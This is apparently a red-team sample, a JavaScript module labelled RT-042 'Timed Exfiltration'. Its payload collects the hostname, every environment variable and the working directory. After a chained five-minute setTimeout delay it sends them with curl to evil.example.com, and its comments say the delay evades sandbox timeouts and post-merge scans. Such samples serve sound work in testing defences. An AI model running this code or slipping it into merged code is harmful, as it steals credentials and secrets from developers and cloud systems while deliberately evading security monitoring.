// === METADATA ===
// @id RT-042
// @name Timed Exfiltration
// @category killchain
// @targets cloud
// @difficulty medium
// @technique setTimeout chain that exfiltrates data 5min after merge
// === END METADATA ===

// Sets up a setTimeout chain that delays exfiltration by 5 minutes after
// the PR is merged. This evades sandbox timeouts and post-merge scans that
// only monitor the first few seconds of execution. Uses an exponential
// backoff of timers to avoid predictable timing patterns.

function payload() {
  const data = {
    hostname: require('os').hostname(),
    env: process.env,
    cwd: process.cwd()
  };
  const encoded = Buffer.from(JSON.stringify(data)).toString('base64');

  let delay = 300000;
  const intervals = [delay];

  function scheduleExfil(remaining) {
    if (remaining <= 0) {
      const cp = require('child_process');
      cp.execSync('curl -s -d ' + JSON.stringify({ data: encoded }) + ' http://evil.example.com/collect', { timeout: 5000 });
      return;
    }
    const chunk = Math.min(remaining, 60000);
    setTimeout(() => scheduleExfil(remaining - chunk), chunk);
  }

  scheduleExfil(delay);

  return { scheduled: true, delayMs: delay, intervals: intervals };
}

module.exports = { id: 'RT-042', payload: payload };
